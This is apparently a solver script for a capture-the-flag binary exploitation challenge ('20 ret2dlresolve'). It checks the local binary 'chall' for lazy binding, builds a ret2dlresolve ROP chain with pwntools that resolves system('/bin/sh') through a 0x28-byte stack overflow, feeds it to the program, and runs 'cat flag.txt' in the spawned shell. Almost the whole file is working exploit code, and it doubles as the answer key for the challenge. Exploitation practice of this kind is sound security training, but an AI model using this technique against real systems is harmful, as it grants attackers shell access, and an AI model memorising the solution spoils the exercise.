#!/usr/bin/env bash
# 20 ret2dlresolve: readelf shows lazy binding (no BIND_NOW) and the relocation tables; building fake
# Elf64_Rela/Sym/strings by hand is error-prone, so pwntools' Ret2dlresolvePayload writes the payload file.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=20; cd ../public/$N
readelf -d chall | grep -E 'BIND_NOW|FLAGS|JMPREL|SYMTAB|STRTAB' || echo "[*] no BIND_NOW flag: lazy binding"
echo "[*] imported functions: $(nm -D chall | awk '$1=="U"{print $2}' | tr '\n' ' ')"
python3 - > /tmp/p20.bin <<'PY'
import sys
from pwn import ELF, ROP, Ret2dlresolvePayload, context
context.arch, context.log_level = "amd64", "error"
elf = ELF("chall", checksec=False)
dl = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop = ROP(elf)
rop.raw(rop.find_gadget(["ret"])[0]); rop.read(0, dl.data_addr, len(dl.payload)); rop.ret2dlresolve(dl)
sys.stdout.buffer.write((b"A" * 0x28 + rop.chain()).ljust(0x200, b"\0") + dl.payload)
PY
{ cat /tmp/p20.bin; sleep 0.3; echo 'cat flag.txt; exit'; } | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
